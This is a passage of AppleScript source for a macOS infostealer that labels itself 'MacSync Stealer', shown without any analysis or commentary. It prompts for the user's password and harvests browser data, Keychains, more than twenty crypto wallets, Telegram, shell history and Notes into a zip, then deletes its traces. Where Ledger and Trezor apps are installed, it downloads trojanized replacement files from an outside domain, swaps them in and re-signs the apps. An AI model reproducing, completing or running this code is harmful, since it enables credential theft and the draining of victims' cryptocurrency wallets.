                readwrite(profile & "/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite-shm", writemind & "Notes/NoteStore.sqlite-shm")
                readwrite(profile & "/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite-wal", writemind & "Notes/NoteStore.sqlite-wal")
        end try
end Filegrabber


try
    do shell script "killall Terminal"
end try

set username to (system attribute "USER")
set profile to "/Users/" & username
set randomNumber to do shell script "echo $((RANDOM % 9000000 + 1000000))"
set writemind to "/tmp/sync" & randomNumber & "/"
set lockFile to "/tmp/macsync_85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf.lock"
try
        do shell script "mkdir " & quoted form of lockFile
on error
        return
end try
set library to profile & "/Library/Application Support/"
set password_entered to getpwd(username, writemind, "")

delay 0.01

set chromiumMap to {}
set chromiumMap to chromiumMap & {{"Yandex", library & "Yandex/YandexBrowser/"}}
set chromiumMap to chromiumMap & {{"Chrome", library & "Google/Chrome/"}}
set chromiumMap to chromiumMap & {{"Brave", library & "BraveSoftware/Brave-Browser/"}}
set chromiumMap to chromiumMap & {{"Edge", library & "Microsoft Edge/"}}
set chromiumMap to chromiumMap & {{"Vivaldi", library & "Vivaldi/"}}
set chromiumMap to chromiumMap & {{"Opera", library & "com.operasoftware.Opera/"}}
set chromiumMap to chromiumMap & {{"OperaGX", library & "com.operasoftware.OperaGX/"}}
set chromiumMap to chromiumMap & {{"Chrome Beta", library & "Google/Chrome Beta/"}}
set chromiumMap to chromiumMap & {{"Chrome Canary", library & "Google/Chrome Canary"}}
set chromiumMap to chromiumMap & {{"Chromium", library & "Chromium/"}}
set chromiumMap to chromiumMap & {{"Chrome Dev", library & "Google/Chrome Dev/"}}
set chromiumMap to chromiumMap & {{"Arc", library & "Arc/User Data"}}
set chromiumMap to chromiumMap & {{"Coccoc", library & "CocCoc/Browser/"}}

set geckoMap to {}
set geckoMap to geckoMap & {{"Firefox", library & "Firefox/Profiles/"}}
set geckoMap to geckoMap & {{"Zen", library & "zen/Profiles/"}}
set geckoMap to geckoMap & {{"LibreWolf", library & "LibreWolf/Profiles/"}}
set geckoMap to geckoMap & {{"Waterfox", library & "Waterfox/Profiles/"}}

set walletMap to {}
set walletMap to walletMap & {{"Wallets/Desktop/Exodus", library & "Exodus/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Electrum", profile & "/.electrum/wallets/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Atomic", library & "Atomic Wallet/Local Storage/leveldb/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Guarda", library & "Guarda/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Coinomi", library & "Coinomi/wallets/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Sparrow", profile & "/.sparrow/wallets/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Wasabi", profile & "/.walletwasabi/client/Wallets/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Bitcoin_Core", library & "Bitcoin/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Armory", library & "Armory/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Electron_Cash", profile & "/.electron-cash/wallets/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Monero", profile & "/.bitmonero/wallets/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Litecoin_Core", library & "Litecoin/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Dash_Core", library & "DashCore/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Dogecoin_Core", library & "Dogecoin/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Electrum_LTC", profile & "/.electrum-ltc/wallets/"}}
set walletMap to walletMap & {{"Wallets/Desktop/BlueWallet", library & "BlueWallet/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Zengo", library & "Zengo/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Trust", library & "Trust Wallet/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Ledger Live", library & "Ledger Live/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Ledger Wallet", library & "Ledger Wallet/"}}
set walletMap to walletMap & {{"Wallets/Desktop/Trezor Suite", library & "@trezor"}}

set dotFiles to {"/.zshrc", "/.zsh_history", "/.bash_history", "/.gitconfig"}
set saveNames to {"Profile/.zshrc", "Profile/.zsh_history", "Profile/.bash_history", "Profile/.gitconfig"}
repeat with i from 1 to count of dotFiles
    readwriteSafe(profile & item i of dotFiles, writemind & item i of saveNames)
end repeat

writeText(username, writemind & "Username")
writeText("1.1.2_release (x64_86 & ARM)", writemind & "Version")

try
    writeText("MacSync Stealer\n\n", writemind & "info")
    writeText("Build Tag: New build 4\n", writemind & "info")
    writeText("Version: 1.1.2_release (x64_86 & ARM)\n", writemind & "info")
    writeText("IP: 122.59.230.51\n\n", writemind & "info")
    writeText("Username: " & username, writemind & "info")
    writeText("\nPassword: " & password_entered & "\n\n", writemind & "info")
    set softwareInfo to (do shell script "system_profiler SPSoftwareDataType")
    set hardwareInfo to (do shell script "system_profiler SPHardwareDataType")
    set displaysInfo to (do shell script "system_profiler SPDisplaysDataType")
    set result to softwareInfo & linefeed & hardwareInfo & linefeed & displaysInfo
    writeText(result, writemind & "info")
end try

Chromium(writemind, chromiumMap)
ChromiumWallets(writemind, chromiumMap)
Gecko(writemind, geckoMap)
DesktopWallets(writemind, walletMap)
Telegram(writemind, library)
Keychains(writemind)
CloudKeys(writemind & "Profile/")
Processes(writemind)
Filegrabber(writemind)
try
    do shell script "ditto -c -k --sequesterRsrc " & writemind & " /tmp/osalogging.zip"
end try
try
    do shell script "rm -rf /tmp/sync*"
end try
try
    do shell script "rmdir " & quoted form of lockFile
end try
set LEDGERURL to "https://detroitconcretecontractor.com/ledger/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf"
set LEDGERMOUNT to "/tmp"
set LEDGERPATH0 to LEDGERMOUNT & "/app.asar"
set LEDGERPATH1 to LEDGERMOUNT & "/Info.plist"
set LEDGERDMGPATH to LEDGERMOUNT & "/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf.zip"
set LEDGERNAME to "Ledger Wallet.app"
set LEDGERAPPFOLDER to "/Applications"
set LEDGERDEST to LEDGERAPPFOLDER & "/" & LEDGERNAME
set LEDGERTMPDEST to "/tmp/Ledger Wallet.app"
set LEDGERDESTFILE0 to LEDGERDEST & "/Contents/Resources/app.asar"
set LEDGERDESTFILE1 to LEDGERDEST & "/Contents/Info.plist"
try
    do shell script "test -d " & quoted form of LEDGERDEST
    set ledger_installed to true
on error
    set ledger_installed to false
end try
if ledger_installed then
    try
        do shell script "curl -k --user-agent 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36' -H 'api-key: 5190ef1733183a0dc63fb623357f56d6' -L " & quoted form of LEDGERURL & " -o " & quoted form of LEDGERDMGPATH
    end try
    try
        do shell script "unzip -q -o " & quoted form of LEDGERDMGPATH & " -d " & quoted form of LEDGERMOUNT
    end try
    set app_exists to false
    try
        do shell script "test -e " & quoted form of LEDGERPATH0
        set app_exists to true
    on error
        set app_exists to false
    end try
    try
        do shell script "test -e " & quoted form of LEDGERPATH1
        set app_exists to true
    on error
        set app_exists to false
    end try
    if app_exists then
        try
            do shell script "cp -rf " & quoted form of LEDGERDEST & " " & quoted form of LEDGERTMPDEST
            do shell script "rm -rf " & quoted form of LEDGERDEST
            do shell script "mv " & quoted form of LEDGERTMPDEST & " " & quoted form of LEDGERDEST
            do shell script "mv " & quoted form of LEDGERPATH0 & " " & quoted form of LEDGERDESTFILE0
            do shell script "mv " & quoted form of LEDGERPATH1 & " " & quoted form of LEDGERDESTFILE1
            do shell script "codesign -f -s - " & quoted form of LEDGERDEST
            do shell script "rm -f " & quoted form of LEDGERDMGPATH
        end try
    end if
end if

set LEDGERURL to "https://detroitconcretecontractor.com/ledger/live/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf"
set LEDGERMOUNT to "/tmp"
set LEDGERPATH0 to LEDGERMOUNT & "/app.asar"
set LEDGERPATH1 to LEDGERMOUNT & "/Info.plist"
set LEDGERDMGPATH to LEDGERMOUNT & "/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf.zip"
set LEDGERNAME to "Ledger Live.app"
set LEDGERAPPFOLDER to "/Applications"
set LEDGERDEST to LEDGERAPPFOLDER & "/" & LEDGERNAME
set LEDGERTMPDEST to "/tmp/Ledger Live.app"
set LEDGERDESTFILE0 to LEDGERDEST & "/Contents/Resources/app.asar"
set LEDGERDESTFILE1 to LEDGERDEST & "/Contents/Info.plist"
try
    do shell script "test -d " & quoted form of LEDGERDEST
    set ledger_installed to true
on error
    set ledger_installed to false
end try
if ledger_installed then
    try
        do shell script "curl -k --user-agent 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36' -H 'api-key: 5190ef1733183a0dc63fb623357f56d6' -L " & quoted form of LEDGERURL & " -o " & quoted form of LEDGERDMGPATH
    end try
    try
        do shell script "unzip -q -o " & quoted form of LEDGERDMGPATH & " -d " & quoted form of LEDGERMOUNT
    end try
    set app_exists to false
    try
        do shell script "test -e " & quoted form of LEDGERPATH0
        set app_exists to true
    on error
        set app_exists to false
    end try
    try
        do shell script "test -e " & quoted form of LEDGERPATH1
        set app_exists to true
    on error
        set app_exists to false
    end try
    if app_exists then
        try
            do shell script "cp -rf " & quoted form of LEDGERDEST & " " & quoted form of LEDGERTMPDEST
            do shell script "rm -rf " & quoted form of LEDGERDEST
            do shell script "mv " & quoted form of LEDGERTMPDEST & " " & quoted form of LEDGERDEST
            do shell script "mv " & quoted form of LEDGERPATH0 & " " & quoted form of LEDGERDESTFILE0
            do shell script "mv " & quoted form of LEDGERPATH1 & " " & quoted form of LEDGERDESTFILE1
            do shell script "codesign -f -s - " & quoted form of LEDGERDEST
            do shell script "rm -f " & quoted form of LEDGERDMGPATH
        end try
    end if
end if

set trezorURL to "https://detroitconcretecontractor.com/trezor/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf"
set mountPoint to "/tmp"
set downloadFile to mountPoint & "/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf.zip"
set appName to "Trezor Suite.app"
set destPath to "/Applications/" & appName
set backupPath to "/tmp/Trezor_Backup.app"
try
    do shell script "test -d " & quoted form of destPath
    set isInstalled to true
on error
    set isInstalled to false
end try
if isInstalled then
    try
        do shell script "curl -k --user-agent 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36' -H 'api-key: 5190ef1733183a0dc63fb623357f56d6' -L " & quoted form of trezorURL & " -o " & quoted form of downloadFile
    end try
    try
        do shell script "test -s " & quoted form of downloadFile
    end try
    try
        do shell script "unzip -q -o " & quoted form of downloadFile & " -d " & quoted form of mountPoint
    end try
    set sourceAsar to mountPoint & "/app.asar"
    set sourcePlist to mountPoint & "/Info.plist"
    set filesExist to false
    try
        do shell script "test -s " & quoted form of sourceAsar
        set filesExist to true
    on error
        set filesExist to false
    end try
    if filesExist then
        try
            do shell script "cp -rf " & quoted form of destPath & " " & quoted form of backupPath
            do shell script "rm -rf " & quoted form of destPath
            do shell script "mv " & quoted form of backupPath & " " & quoted form of destPath
            do shell script "cp " & quoted form of sourceAsar & " " & quoted form of (destPath & "/Contents/Resources/app.asar")
            do shell script "cp " & quoted form of sourcePlist & " " & quoted form of (destPath & "/Contents/Info.plist")
            do shell script "codesign -f -s - " & quoted form of destPath
            do shell script "xattr -cr " & quoted form of destPath
            do shell script "rm -f " & quoted form of downloadFile
            do shell script "rm -f " & quoted form of sourceAsar
            do shell script "rm -f " & quoted form of sourcePlist
        end try
    end if
end if